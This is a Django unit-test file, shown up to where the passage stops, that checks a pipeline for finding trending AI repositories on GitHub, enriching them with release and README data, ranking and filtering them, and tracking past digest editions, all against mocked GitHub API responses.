import base64
from datetime import date, datetime, timezone as dt_timezone
import io
import json
import os
from pathlib import Path
from unittest.mock import patch
from urllib.error import HTTPError

from django.core.management import call_command
from django.core.management.base import CommandError
from django.test import TestCase, override_settings

from blog.github_roundup import (
    _edition_window_bounds,
    is_qualifying_return_release,
    GITHUB_ROUNDUP_SCHEMA,
    GITHUB_SECTION_LABELS,
    GITHUB_SERIES_DESCRIPTION,
    GITHUB_SERIES_NAME,
    GITHUB_SERIES_SLUG,
    MAX_GITHUB_BOOLEAN_OPERATORS,
    MAX_WATCHLIST_REPOS,
    GitHubApiBudget,
    GitHubRateLimitError,
    GitHubRoundupError,
    GitHubSynthesisValidationError,
    RepoCandidate,
    _clean_verified_homepage,
    _github_get_json_with_backoff,
    _plain_text,
    allowed_urls_for_repo,
    allowed_urls_for_repos,
    build_deterministic_payload,
    build_github_tickers,
    build_search_queries,
    classify_license,
    clean_readme_text,
    count_boolean_operators,
    discover_repositories,
    discover_watchlist_releases,
    enforce_grounded_github_urls,
    enrich_repositories,
    ensure_github_series,
    extract_readme_dossier,
    filter_recently_featured,
    is_build_number_tag,
    is_major_release_tag,
    is_prerelease_tag,
    lookup_hackerstack_corroboration,
    resolve_watchlist,
    run_github_roundup_pipeline,
    score_repo_with_jev,
    score_repository_signals,
    select_repos_with_runner_ups,
    synthesize_github_with_openai,
    validate_and_assemble_github_payload,
    verify_github_roundup_edition,
)
from blog.intake import (
    DEFAULT_SERIES_SLUG,
    IntakeError,
    publish_digest,
    submit_digest,
)
from blog.models import Digest, FeedItem, Series
from blog.testing import StarSourcesStub
from blog.morning_digest import OPENAI_DIGEST_SCHEMA
from hackerstack.models import Evidence, Resource

TEST_STORAGES = {
    "default": {"BACKEND": "django.core.files.storage.FileSystemStorage"},
    "staticfiles": {"BACKEND": "django.contrib.staticfiles.storage.StaticFilesStorage"},
}


class _FakeHTTPResponse:
    def __init__(self, payload, status=200, headers=None):
        self._body = json.dumps(payload).encode("utf-8")
        self.status = status
        self.headers = headers or {}

    def read(self):
        return self._body

    def __enter__(self):
        return self

    def __exit__(self, exc_type, exc, tb):
        return False


def _make_search_repo(
    full_name="acme/agent-orchestrator",
    *,
    stars=1200,
    forks=140,
    open_issues=18,
    language="Python",
    license_spdx="MIT",
    topics=None,
    homepage="https://acme-agents.dev",
    description="Composable multi-agent workflow runtime with deterministic replay.",
    created_at="2026-12-01T10:00:00Z",
    pushed_at="2026-12-06T12:00:00Z",
    archived=False,
    fork=False,
):
    owner, name = full_name.split("/", 1)
    return {
        "full_name": full_name,
        "name": name,
        "owner": {"login": owner},
        "html_url": f"https://github.com/{full_name}",
        "description": description,
        "stargazers_count": stars,
        "forks_count": forks,
        "open_issues_count": open_issues,
        "language": language,
        "license": {"spdx_id": license_spdx} if license_spdx else None,
        "topics": topics if topics is not None else ["agents", "mcp", "workflow"],
        "homepage": homepage,
        "created_at": created_at,
        "pushed_at": pushed_at,
        "archived": archived,
        "fork": fork,
    }


def _sample_candidates(base_year=2026, base_month=12, base_day=6):
    """Build temporally consistent sample candidates on or before the edition date."""
    d_end = date(base_year, base_month, base_day)
    created_recent = date(base_year, base_month, max(1, base_day - 4)).isoformat()
    created_older = date(base_year, base_month, max(1, base_day - 5)).isoformat()
    pushed_iso = f"{d_end.isoformat()}T12:00:00Z"
    rel_iso = (
        f"{date(base_year, base_month, max(1, base_day - 1)).isoformat()}T15:00:00Z"
    )
    candidates = [
        RepoCandidate(
            full_name="acme/agent-orchestrator",
            owner="acme",
            name="agent-orchestrator",
            html_url="https://github.com/acme/agent-orchestrator",
            description="Deterministic multi-agent orchestration engine with MCP tool sandboxing.",
            stars=1800,
            forks=210,
            open_issues=24,
            language="Python",
            license_spdx="MIT",
            topics=["agents", "mcp", "workflow", "coding-agent"],
            homepage="https://acme-agents.dev",
            created_at=f"{created_recent}T00:00:00Z",
            pushed_at=pushed_iso,
            latest_release_tag="v1.0.0",
            latest_release_name="v1.0.0",
            latest_release_url="https://github.com/acme/agent-orchestrator/releases/tag/v1.0.0",
            latest_release_published_at=rel_iso,
            latest_release_body="First stable release with replayable MCP traces.",
            readme_excerpt="Agent Orchestrator executes tool-using workflows with reproducible checkpoints and sandboxing.",
            quick_try_commands=["uv tool install agent-orchestrator"],
            requirements_summary="Python 3.11+, OPENAI_API_KEY",
            root_entries=["pyproject.toml", "src", "tests", ".github", "README.md"],
            root_fetch_status="ok",
            readme_fetch_status="ok",
            release_fetch_status="ok",
            enriched=True,
        ),
        RepoCandidate(
            full_name="fastml/tiny-vllm",
            owner="fastml",
            name="tiny-vllm",
            html_url="https://github.com/fastml/tiny-vllm",
            description="Zero-dependency quantized LLM inference server in Rust and CUDA.",
            stars=1100,
            forks=95,
            open_issues=12,
            language="Rust",
            license_spdx="Apache-2.0",
            topics=["llm", "inference", "quantization", "cuda"],
            homepage="https://tiny-vllm.io",
            created_at=f"{created_older}T00:00:00Z",
            pushed_at=pushed_iso,
            latest_release_tag="v0.4.0",
            latest_release_url="https://github.com/fastml/tiny-vllm/releases/tag/v0.4.0",
            latest_release_published_at=rel_iso,
            readme_excerpt="Tiny-vLLM runs 4-bit quantized models at 180 tokens/sec on consumer GPUs.",
            quick_try_commands=["cargo install tiny-vllm"],
            requirements_summary="CUDA 12.1, NVIDIA GPU",
            root_entries=["Cargo.toml", "src", "tests", "README.md"],
            root_fetch_status="ok",
            readme_fetch_status="ok",
            release_fetch_status="ok",
            enriched=True,
        ),
        RepoCandidate(
            full_name="evalhq/bench-harness",
            owner="evalhq",
            name="bench-harness",
            html_url="https://github.com/evalhq/bench-harness",
            description="Reproducible eval harness and trajectory grader for LLM agents.",
            stars=640,
            forks=72,
            open_issues=9,
            language="Python",
            license_spdx="MIT",
            topics=["evals", "benchmarks", "observability", "tracing"],
            homepage="",
            created_at=f"{created_recent}T00:00:00Z",
            pushed_at=pushed_iso,
            readme_excerpt="Bench Harness compares prompt and model revisions on versioned golden datasets.",
            root_entries=["pyproject.toml", "benchmarks", "tests", "README.md"],
            root_fetch_status="ok",
            readme_fetch_status="ok",
            release_fetch_status="not_found",
            enriched=True,
        ),
        RepoCandidate(
            full_name="syslab/microbox",
            owner="syslab",
            name="microbox",
            html_url="https://github.com/syslab/microbox",
            description="Sub-50ms lightweight microVM sandbox CLI for untrusted AI agent code execution.",
            stars=520,
            forks=48,
            open_issues=7,
            language="Go",
            license_spdx="BSD-3-Clause",
            topics=["sandbox", "cli", "devtools", "runtime", "code-execution"],
            homepage="https://microbox.sh",
            created_at=f"{created_recent}T12:00:00Z",
            pushed_at=pushed_iso,
            readme_excerpt="Microbox boots ephemeral isolated Linux sandboxes for coding agents directly from the CLI.",
            root_entries=["go.mod", "cmd", "tests", "README.md"],
            root_fetch_status="ok",
            readme_fetch_status="ok",
            release_fetch_status="not_found",
            enriched=True,
        ),
        RepoCandidate(
            full_name="extra/ai-cli-runner",
            owner="extra",
            name="ai-cli-runner",
            html_url="https://github.com/extra/ai-cli-runner",
            description="Fast terminal task runner for AI agent evaluation monorepos.",
            stars=210,
            forks=15,
            open_issues=3,
            language="Rust",
            license_spdx="MIT",
            topics=["cli", "devtools", "agents", "evals"],
            homepage="",
            created_at=f"{created_older}T00:00:00Z",
            pushed_at=pushed_iso,
            root_entries=["Cargo.toml", "src", "README.md"],
            root_fetch_status="ok",
            readme_fetch_status="not_found",
            release_fetch_status="not_found",
            enriched=True,
        ),
    ]
    for repo in candidates:
        repo.stars_gained = repo.stars
    return candidates


class DiscoveryAndWatchlistTests(TestCase):
    def test_default_search_queries_respect_operator_limits_and_date_bounds(self):
        queries = build_search_queries(date(2026, 12, 6), since_days=7, min_stars=50)
        self.assertGreaterEqual(len(queries), 4)
        for q in queries:
            self.assertLessEqual(
                count_boolean_operators(q),
                MAX_GITHUB_BOOLEAN_OPERATORS,
                f"Query exceeded GitHub Boolean operator limit: {q}",
            )
            self.assertRegex(
                q,
                r"created:2026-1(1-30|0-07)\.\.2026-12-06|pushed:>=2026-11-30",
            )
            self.assertIn("archived:false", q)
            self.assertIn("fork:false", q)
            # B1 regression: GitHub repo search returns 0 or 422 for `topic:` + `OR`
            self.assertFalse(
                "topic:" in q and " OR " in q,
                f"Query must not combine `topic:` with `OR`: {q}",
            )
        self.assertTrue(any("pushed:" in q and "created:" not in q for q in queries))
        for q in (q for q in queries if " OR " in q):
            self.assertIn("in:name,description,topics", q)
            self.assertIn(" OR ", q)

    def test_discover_dedupes_case_insensitively_and_sends_token_header(self):
        seen_headers = []
        responses = [
            _FakeHTTPResponse(
                {
                    "incomplete_results": True,
                    "items": [
                        _make_search_repo(
                            "Acme/Agent-OS", stars=900, topics=["agents"], homepage=""
                        ),
                        _make_search_repo("org/forked-repo", stars=800, fork=True),
                        _make_search_repo(
                            "org/archived-repo", stars=700, archived=True
                        ),
                        _make_search_repo("org/tiny-repo", stars=20),
                    ],
                }
            ),
            _FakeHTTPResponse(
                {
                    "incomplete_results": False,
                    "items": [
                        _make_search_repo(
                            "acme/agent-os",
                            stars=950,
                            topics=["mcp", "workflow"],
                            homepage="https://agent-os.dev?utm_source=gh",
                        ),
                        _make_search_repo(
                            "ml/fast-infer", stars=600, topics=["inference"]
                        ),
                    ],
                }
            ),
        ]

        def fake_urlopen(req, timeout=15):
            seen_headers.append(dict(req.header_items()))
            return responses.pop(0)

        warnings = []
        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            repos = discover_repositories(
                ref_date=date(2026, 12, 6),
                since_days=7,
                min_stars=50,
                token="ghp_test_token_123",
                queries=["q1", "q2"],
                warnings=warnings,
            )

        self.assertEqual(len(repos), 2)
        self.assertTrue(any("incomplete_results" in w for w in warnings))
        by_key = {r.canonical_key: r for r in repos}
        self.assertIn("acme/agent-os", by_key)
        self.assertIn("ml/fast-infer", by_key)
        self.assertEqual(by_key["acme/agent-os"].stars, 950)
        self.assertEqual(
            set(by_key["acme/agent-os"].topics), {"agents", "mcp", "workflow"}
        )
        self.assertEqual(by_key["acme/agent-os"].homepage, "https://agent-os.dev/")
        self.assertEqual(
            seen_headers[0].get("Authorization"), "Bearer ghp_test_token_123"
        )
        self.assertIn(
            "RohansWeblogGitHubRoundup", seen_headers[0].get("User-agent", "")
        )

    def test_watchlist_lane_admits_established_in_window_release_and_skips_old_or_prerelease(
        self,
    ):
        # Cap at MAX_WATCHLIST_REPOS (12)
        many = [f"org/repo-{i}" for i in range(20)]
        self.assertEqual(len(resolve_watchlist(many)), MAX_WATCHLIST_REPOS)

        def fake_urlopen(req, timeout=15):
            url = req.full_url
            if "/repos/vllm-project/vllm/releases" in url:
                return _FakeHTTPResponse(
                    [
                        {
                            "id": 9001,
                            "tag_name": "v0.7.0-rc.1",
                            "html_url": "https://github.com/vllm-project/vllm/releases/tag/v0.7.0-rc.1",
                            "published_at": "2026-12-06T08:00:00Z",
                            "draft": False,
                            "prerelease": True,
                            "body": "RC build",
                        },
                        {
                            "id": 9000,
                            "tag_name": "v0.6.5",
                            "name": "vLLM 0.6.5",
                            "html_url": "https://github.com/vllm-project/vllm/releases/tag/v0.6.5",
                            "published_at": "2026-12-04T16:00:00Z",
                            "draft": False,
                            "prerelease": False,
                            "body": "Added FP8 KV cache kernels.",
                        },
                    ]
                )
            if url.endswith("/repos/vllm-project/vllm"):
                return _FakeHTTPResponse(
                    _make_search_repo(
                        "vllm-project/vllm",
                        stars=45000,
                        forks=6200,
                        language="Python",
                        license_spdx="Apache-2.0",
                        topics=["llm", "inference", "vllm", "cuda"],
                        created_at="2023-02-09T00:00:00Z",
                        pushed_at="2026-12-06T10:00:00Z",
                    )
                )
            if "/repos/old/stale-engine/releases" in url:
                return _FakeHTTPResponse(
                    [
                        {
                            "id": 1001,
                            "tag_name": "v1.0.0",
                            "html_url": "https://github.com/old/stale-engine/releases/tag/v1.0.0",
                            "published_at": "2026-10-01T00:00:00Z",
                            "draft": False,
                            "prerelease": False,
                            "body": "Old release.",
                        }
                    ]
                )
            if "/repos/pre/only-rc/releases" in url:
                return _FakeHTTPResponse(
                    [
                        {
                            "id": 1002,
                            "tag_name": "v2.0.0-rc.1",
                            "html_url": "https://github.com/pre/only-rc/releases/tag/v2.0.0-rc.1",
                            "published_at": "2026-12-05T00:00:00Z",
                            "draft": False,
                            "prerelease": False,
                            "body": "RC tagged without prerelease flag.",
                        }
                    ]
                )
            raise HTTPError(url, 404, "Not Found", {}, io.BytesIO(b"{}"))

        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            hits = discover_watchlist_releases(
                ref_date=date(2026, 12, 6),
                since_days=7,
                watchlist=[
                    "vllm-project/vllm",
                    "old/stale-engine",
                    "pre/only-rc",
                ],
            )

        self.assertEqual(len(hits), 1)
        vllm = hits[0]
        self.assertEqual(vllm.full_name, "vllm-project/vllm")
        self.assertTrue(vllm.is_watchlist)
        self.assertEqual(vllm.discovery_reason, "watchlist_release")
        self.assertEqual(vllm.latest_release_tag, "v0.6.5")
        self.assertEqual(vllm.event_tag, "v0.6.5")
        self.assertEqual(vllm.event_id, "9000")
        self.assertEqual(
            vllm.event_url,
            "https://github.com/vllm-project/vllm/releases/tag/v0.6.5",
        )
        self.assertEqual(vllm.event_timestamp, "2026-12-04T16:00:00Z")

        # An established release competes on the stars it gained, not its total
        vllm.stars_gained = 1500
        others = _sample_candidates()
        pool = [*others, vllm]
        score_repository_signals(pool, ref_date=date(2026, 12, 6), since_days=7)
        selected, _ = select_repos_with_runner_ups(pool, max_items=4)
        self.assertIn("vllm-project/vllm", [r.canonical_key for r in selected])

    def test_backoff_retries_on_429_and_503(self):
        attempts = {"n": 0}

        def fake_urlopen(req, timeout=15):
            attempts["n"] += 1
            if attempts["n"] == 1:
                raise HTTPError(
                    req.full_url,
                    429,
                    "Too Many Requests",
                    {"Retry-After": "0"},
                    io.BytesIO(b"rate limit"),
                )
            if attempts["n"] == 2:
                raise HTTPError(
                    req.full_url,
                    503,
                    "Service Unavailable",
                    {},
                    io.BytesIO(b"unavailable"),
                )
            return _FakeHTTPResponse({"items": [{"ok": True}]})

        with (
            patch("blog.github_roundup.urlopen", side_effect=fake_urlopen),
            patch("blog.github_roundup.time.sleep") as mock_sleep,
        ):
            data = _github_get_json_with_backoff(
                "https://api.github.com/search/repositories?q=test"
            )

        self.assertEqual(attempts["n"], 3)
        self.assertEqual(data["items"], [{"ok": True}])
        self.assertEqual(mock_sleep.call_count, 2)

    def test_discover_handles_rate_limit_gracefully_after_partial_success(self):
        calls = {"n": 0}

        def fake_urlopen(req, timeout=15):
            calls["n"] += 1
            if calls["n"] == 1:
                return _FakeHTTPResponse(
                    {"items": [_make_search_repo("acme/first-repo", stars=300)]}
                )
            raise HTTPError(
                req.full_url,
                403,
                "Forbidden",
                {"X-RateLimit-Remaining": "0"},
                io.BytesIO(b"API rate limit exceeded"),
            )

        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            repos = discover_repositories(
                ref_date=date(2026, 12, 6),
                queries=["q1", "q2", "q3"],
            )

        self.assertEqual(len(repos), 1)
        self.assertEqual(repos[0].full_name, "acme/first-repo")
        self.assertEqual(calls["n"], 2)

    def test_discover_raises_rate_limit_if_first_query_fails(self):
        def fake_urlopen(req, timeout=15):
            raise HTTPError(
                req.full_url,
                403,
                "Forbidden",
                {"X-RateLimit-Remaining": "0"},
                io.BytesIO(b"API rate limit exceeded"),
            )

        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            with self.assertRaises(GitHubRateLimitError):
                discover_repositories(ref_date=date(2026, 12, 6), queries=["q1"])


class EnrichmentAndBudgetTests(TestCase):
    def test_enrich_fetches_release_readme_dossier_and_root_entries(self):
        raw_readme = (
            "<!-- comment -->\n"
            "[![Build](https://img.shields.io/badge/build-passing-green)](https://ci.example)\n"
            "<div><h1>Agent OS</h1><p>Deterministic tool runtime for production agents.</p></div>\n"
            + ("Background overview filler text. " * 110)
            + "\n\n## Installation\n"
            "```bash\n"
            "uv tool install agent-os\n"
            "pip install agent-os\n"
            "```\n\n"
            "## Requirements\n"
            "Requires Python 3.11+, CUDA 12.1, and OPENAI_API_KEY.\n\n"
            "## Limitations\n"
            "Windows native sandboxing is not yet supported.\n"
        )
        self.assertGreater(len(raw_readme), 3200)
        b64_readme = base64.b64encode(raw_readme.encode("utf-8")).decode("ascii")

        def fake_urlopen(req, timeout=15):
            if req.full_url.endswith("/releases/latest"):
                return _FakeHTTPResponse(
                    {
                        "id": 42,
                        "tag_name": "v2.0.0",
                        "name": "v2.0.0 Stable",
                        "html_url": "https://github.com/acme/agent-os/releases/tag/v2.0.0",
                        "published_at": "2026-12-05T12:00:00Z",
                        "body": "<b>Major release</b> with native MCP support.",
                    }
                )
            if req.full_url.endswith("/readme"):
                return _FakeHTTPResponse({"encoding": "base64", "content": b64_readme})
            if req.full_url.endswith("/contents"):
                return _FakeHTTPResponse(
                    [
                        {"name": "pyproject.toml"},
                        {"name": "src"},
                        {"name": "tests"},
                        {"name": ".github"},
                        {"name": "README.md"},
                    ]
                )
            raise HTTPError(req.full_url, 404, "Not Found", {}, io.BytesIO(b"{}"))

        cand = RepoCandidate(
            full_name="acme/agent-os",
            owner="acme",
            name="agent-os",
            html_url="https://github.com/acme/agent-os",
        )
        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            enrich_repositories([cand], max_workers=1)

        self.assertEqual(cand.latest_release_tag, "v2.0.0")
        self.assertEqual(cand.release_fetch_status, "ok")
        self.assertEqual(cand.readme_fetch_status, "ok")
        self.assertEqual(cand.root_fetch_status, "ok")
        self.assertNotIn("<b>", cand.latest_release_body)
        self.assertIn("Deterministic tool runtime", cand.readme_excerpt)
        self.assertNotIn("<div>", cand.readme_excerpt)
        self.assertNotIn("shields.io", cand.readme_excerpt)
        self.assertLessEqual(len(cand.readme_excerpt), 2810)
        # P1.1: Late sections after char 2,800 retained!
        self.assertEqual(
            cand.quick_try_commands,
            ["uv tool install agent-os", "pip install agent-os"],
        )
        self.assertIn("CUDA 12.1", cand.requirements_summary)
        self.assertIn("OPENAI_API_KEY", cand.requirements_summary)
        self.assertIn("Windows native sandboxing", cand.readme_dossier["limitations"])
        self.assertIn("pyproject.toml", cand.root_entries)

    def test_failed_release_enrichment_still_collects_readme_and_root_contents(self):
        b64 = base64.b64encode(b"# Tool\nReal inference library.").decode("ascii")

        def fake_urlopen(req, timeout=15):
            if "/releases" in req.full_url:
                raise HTTPError(
                    req.full_url, 500, "Internal Server Error", {}, io.BytesIO(b"boom")
                )
            if req.full_url.endswith("/readme"):
                return _FakeHTTPResponse({"encoding": "base64", "content": b64})
            if req.full_url.endswith("/contents"):
                return _FakeHTTPResponse([{"name": "Cargo.toml"}, {"name": "src"}])
            raise HTTPError(req.full_url, 404, "Not Found", {}, io.BytesIO(b"{}"))

        cand = RepoCandidate(
            full_name="acme/resilient",
            owner="acme",
            name="resilient",
            html_url="https://github.com/acme/resilient",
        )
        with (
            patch("blog.github_roundup.urlopen", side_effect=fake_urlopen),
            patch("blog.github_roundup.time.sleep"),
        ):
            enrich_repositories([cand], max_workers=1)

        self.assertEqual(cand.release_fetch_status, "failed")
        self.assertEqual(cand.readme_fetch_status, "ok")
        self.assertEqual(cand.root_fetch_status, "ok")
        self.assertIn("Real inference library", cand.readme_excerpt)
        self.assertEqual(cand.root_entries, ["Cargo.toml", "src"])
        self.assertTrue(cand.enriched)

    def test_rate_limit_stops_queued_enrichment_within_in_flight_bound_and_tracks_headers(
        self,
    ):
        touched_repos = set()

        def fake_urlopen(req, timeout=15):
            # Extract repo name from /repos/org/<name>/...
            parts = req.full_url.split("/repos/org/", 1)[1].split("/", 1)
            touched_repos.add(parts[0])
            raise HTTPError(
                req.full_url,
                403,
                "Forbidden",
                {"X-RateLimit-Remaining": "0", "X-RateLimit-Reset": "9999999999"},
                io.BytesIO(b"rate limit exceeded"),
            )

        cands = [
            RepoCandidate(
                full_name=f"org/repo-{i}",
                owner="org",
                name=f"repo-{i}",
                html_url=f"https://github.com/org/repo-{i}",
            )
            for i in range(10)
        ]
        budget = GitHubApiBudget(is_authenticated=False)
        warnings = []
        with patch("blog.github_roundup.urlopen", side_effect=fake_urlopen):
            enrich_repositories(cands, max_workers=2, budget=budget, warnings=warnings)

        # Must stop within configured in-flight bound (<= 2 workers), never running all 10
        self.assertLessEqual(len(touched_repos), 2)
        self.assertTrue(budget.is_rate_limited("core"))
        self.assertTrue(warnings)

        # Successful response with X-RateLimit-Remaining=0 also halts next request
        budget2 = GitHubApiBudget(is_authenticated=False)
        with patch(
            "blog.github_roundup.urlopen",
            return_value=_FakeHTTPResponse(
                {"ok": True},
                headers={"X-RateLimit-Remaining": "0", "X-RateLimit-Resource": "core"},
            ),
        ):
            _github_get_json_with_backoff(
                "https://api.github.com/repos/a/b", budget=budget2, resource="core"
            )
        self.assertTrue(budget2.is_rate_limited("core"))
        with self.assertRaises(GitHubRateLimitError):
            _github_get_json_with_backoff(
                "https://api.github.com/repos/a/c", budget=budget2, resource="core"
            )

    def test_clean_readme_text_strips_html_and_truncates(self):
        cleaned = clean_readme_text(
            "<script>bad</script>Hello world " * 40, max_chars=80
        )
        self.assertNotIn("<script>", cleaned)
        self.assertTrue(cleaned.endswith("..."))
        self.assertLessEqual(len(cleaned), 84)


class SubstanceRankingAndMemoryTests(TestCase):
    def test_awesome_prompt_course_and_unrelated_excluded_with_or_without_jev(self):
        awesome = RepoCandidate(
            full_name="lists/awesome-agents",
            owner="lists",
            name="awesome-agents",
            html_url="https://github.com/lists/awesome-agents",
            description="A curated list of awesome AI agents and MCP servers.",
            stars=9500,
            forks=1800,
            language="",
            license_spdx="MIT",
            topics=["awesome", "awesome-list", "agents", "mcp"],
            created_at="2026-12-04T00:00:00Z",
            pushed_at="2026-12-06T12:00:00Z",
            root_entries=["README.md", "LICENSE"],
            root_fetch_status="ok",
        )
        prompts = RepoCandidate(
            full_name="spam/system-prompts-collection",
            owner="spam",
            name="system-prompts-collection",
            html_url="https://github.com/spam/system-prompts-collection",
            description="Collection of leaked system prompts for LLMs.",
            stars=6000,
            forks=900,
            language="Markdown",
            topics=["prompts", "llm", "system-prompts"],
            created_at="2026-12-03T00:00:00Z",
            pushed_at="2026-12-06T10:00:00Z",
            root_entries=["README.md", "prompts.md"],
            root_fetch_status="ok",
        )
        course = RepoCandidate(
            full_name="edu/llm-course-101",
            owner="edu",
            name="llm-course-101",
            html_url="https://github.com/edu/llm-course-101",
            description="A complete roadmap and tutorial course to learn LLMs.",
            stars=4500,
            forks=700,
            language="",
            topics=["course", "tutorial", "llm"],
            created_at="2026-12-02T00:00:00Z",
            pushed_at="2026-12-06T09:00:00Z",
            root_entries=["README.md", "week1.md"],
            root_fetch_status="ok",
        )
        unrelated = RepoCandidate(
            full_name="food/pasta-recipes-app",
            owner="food",
            name="pasta-recipes-app",
            html_url="https://github.com/food/pasta-recipes-app",
            description="Minimal static recipe book for homemade Italian pasta.",
            stars=5200,
            forks=400,
            language="TypeScript",
            license_spdx="MIT",
            topics=["recipes", "cooking", "web"],
            created_at="2026-12-04T00:00:00Z",
            pushed_at="2026-12-06T09:00:00Z",
            root_entries=["package.json", "src", "README.md"],
            root_fetch_status="ok",
        )
        research = RepoCandidate(
            full_name="lab/small-eval-harness",
            owner="lab",
            name="small-eval-harness",
            html_url="https://github.com/lab/small-eval-harness",
            description="Reproducible benchmark harness for tool-calling LLM agents.",
            stars=90,
            forks=14,
            language="Python",
            license_spdx="Apache-2.0",
            topics=["evals", "benchmarks", "llm"],
            created_at="2026-12-03T00:00:00Z",
            pushed_at="2026-12-06T08:00:00Z",
            root_entries=["benchmarks", "requirements.txt", "README.md"],
            root_fetch_status="ok",
        )
        model_repo = RepoCandidate(
            full_name="weights/open-embed-v2",
            owner="weights",
            name="open-embed-v2",
            html_url="https://github.com/weights/open-embed-v2",
            description="Open multilingual embedding model weights and dataset card.",
            stars=140,
            forks=18,
            language="",
            license_spdx="Apache-2.0",
            topics=["embeddings", "weights", "dataset"],
            created_at="2026-12-02T00:00:00Z",
            pushed_at="2026-12-06T07:00:00Z",
            root_entries=["model_card.md", "config.json", "model.safetensors"],
            root_fetch_status="ok",
        )

        pool = [awesome, prompts, course, unrelated, research, model_repo]
        for repo in pool:
            repo.stars_gained = repo.stars
        score_repository_signals(pool, ref_date=date(2026, 12, 6), since_days=7)

        self.assertEqual(awesome.exclusion_reason, "curated_list")
        self.assertEqual(prompts.exclusion_reason, "prompt_collection")
        self.assertEqual(course.exclusion_reason, "course_only")
        self.assertEqual(unrelated.exclusion_reason, "no_engineering_signal")
        self.assertEqual(research.exclusion_reason, "")
        self.assertEqual(research.substance_kind, "research")
        self.assertEqual(model_repo.exclusion_reason, "")
        self.assertEqual(model_repo.substance_kind, "model_dataset")

        # Without Jev: only substantive repos selected; zero noise in features OR runner-ups
        selected, runner_ups = select_repos_with_runner_ups(
            pool, jev_used=False, max_items=10
        )
        self.assertEqual(
            {r.canonical_key for r in selected},
            {"lab/small-eval-harness", "weights/open-embed-v2"},
        )
        self.assertEqual(runner_ups, [])

        # With Jev enabled (even if Jev failed / didn't score awesome): still excluded!
        selected_jev, runner_ups_jev = select_repos_with_runner_ups(
            pool, jev_used=True, max_items=10
        )
        self.assertEqual(
            {r.canonical_key for r in selected_jev},
            {"lab/small-eval-harness", "weights/open-embed-v2"},
        )
        self.assertEqual(runner_ups_jev, [])

    def test_license_taxonomy_distinguishes_mit_agpl_noassertion_and_missing(self):
        mit = classify_license("MIT")
        agpl = classify_license("AGPL-3.0")
        mpl = classify_license("MPL-2.0")
        noassert = classify_license("NOASSERTION")
        missing = classify_license("")

        self.assertEqual(mit[1], "permissive")
        self.assertIn("MIT", mit[2])
        self.assertEqual(agpl[1], "strong_copyleft")
        self.assertIn("AGPL-3.0", agpl[2])
        self.assertEqual(mpl[1], "weak_copyleft")
        self.assertEqual(noassert[0], "NOASSERTION")
        self.assertEqual(noassert[1], "custom")
        self.assertEqual(missing[0], "")
        self.assertEqual(missing[1], "unknown")
        self.assertNotEqual(noassert[1], missing[1])

    def test_temporal_memory_bounds_prereleases_missing_dates_and_minor_non_semver_returns(
        self,
    ):
        series = ensure_github_series()
        # Prior edition 10 days ago
        Digest.objects.create(
            series=series,
            external_id="2026-11-26",
            status=Digest.STATUS_PUBLISHED,
            title="GitHub AI Trending — November 26, 2026",
            digest_date=date(2026, 11, 26),
            body_md="- [acme/repeat-patch](https://github.com/acme/repeat-patch)",
            payload_json={
                "meta": {
                    "featured_repos": [
                        {"full_name": "acme/repeat-patch", "release_tag": "v1.2.0"},
                        {"full_name": "acme/minor-return", "release_tag": "v0.7.0"},
                        {
                            "full_name": "acme/nonsemver-return",
                            "release_tag": "2026.11",
                        },
                        {"full_name": "acme/prerelease-no", "release_tag": "v1.0.0"},
                        {"full_name": "acme/missing-date", "release_tag": "v1.0.0"},
                        {"full_name": "acme/future-rel", "release_tag": "v1.0.0"},
                        {
                            "full_name": "acme/same-event",
                            "release_tag": "v2.0.0",
                            "event_id": "rel-77",
                        },
                    ]
                }
            },
        )
        # Future edition AFTER ref_date=2026-12-06 must NOT suppress backdated runs!
        Digest.objects.create(
            series=series,
            external_id="2026-12-20",
            status=Digest.STATUS_PUBLISHED,
            title="GitHub AI Trending — December 20, 2026",
            digest_date=date(2026, 12, 20),
            body_md="- [acme/in-future-edition](https://github.com/acme/in-future-edition)",
            payload_json={
                "meta": {
                    "featured_repos": [
                        {"full_name": "acme/in-future-edition", "release_tag": "v1.0.0"}
                    ]
                }
            },
        )

        c_patch = RepoCandidate(
            full_name="acme/repeat-patch",
            owner="acme",
            name="repeat-patch",
            html_url="https://github.com/acme/repeat-patch",
            latest_release_tag="v1.2.1",
            latest_release_published_at="2026-12-05T00:00:00Z",
        )
        c_minor = RepoCandidate(
            full_name="acme/minor-return",
            owner="acme",
            name="minor-return",
            html_url="https://github.com/acme/minor-return",
            latest_release_tag="v0.8.0",
            latest_release_published_at="2026-12-04T00:00:00Z",
        )
        c_nonsemver = RepoCandidate(
            full_name="acme/nonsemver-return",
            owner="acme",
            name="nonsemver-return",
            html_url="https://github.com/acme/nonsemver-return",
            latest_release_tag="2026.12",
            latest_release_published_at="2026-12-03T00:00:00Z",
        )
        c_pre = RepoCandidate(
            full_name="acme/prerelease-no",
            owner="acme",
            name="prerelease-no",
            html_url="https://github.com/acme/prerelease-no",
            latest_release_tag="v2.0.0-rc.1",
            latest_release_published_at="2026-12-05T00:00:00Z",
        )
        c_nodate = RepoCandidate(
            full_name="acme/missing-date",
            owner="acme",
            name="missing-date",
            html_url="https://github.com/acme/missing-date",
            latest_release_tag="v2.0.0",
            latest_release_published_at="",
        )
        c_future_rel = RepoCandidate(
            full_name="acme/future-rel",
            owner="acme",
            name="future-rel",
            html_url="https://github.com/acme/future-rel",
            latest_release_tag="v2.0.0",
            latest_release_published_at="2026-12-12T00:00:00Z",
        )
        c_same_ev = RepoCandidate(
            full_name="acme/same-event",
            owner="acme",
            name="same-event",
            html_url="https://github.com/acme/same-event",
            latest_release_id="rel-77",
            latest_release_tag="v2.0.0",
            latest_release_published_at="2026-12-05T00:00:00Z",
        )
        c_future_ed = RepoCandidate(
            full_name="acme/in-future-edition",
            owner="acme",
            name="in-future-edition",
            html_url="https://github.com/acme/in-future-edition",
        )

        kept, skipped = filter_recently_featured(
            [
                c_patch,
                c_minor,
                c_nonsemver,
                c_pre,
                c_nodate,
                c_future_rel,
                c_same_ev,
                c_future_ed,
            ],
            lookback_days=21,
            ref_date=date(2026, 12, 6),
            since_days=7,
            exclude_date=date(2026, 12, 6),
        )

        kept_keys = {r.canonical_key for r in kept}
        self.assertEqual(skipped, 5)
        self.assertEqual(
            kept_keys,
            {
                "acme/minor-return",
                "acme/nonsemver-return",
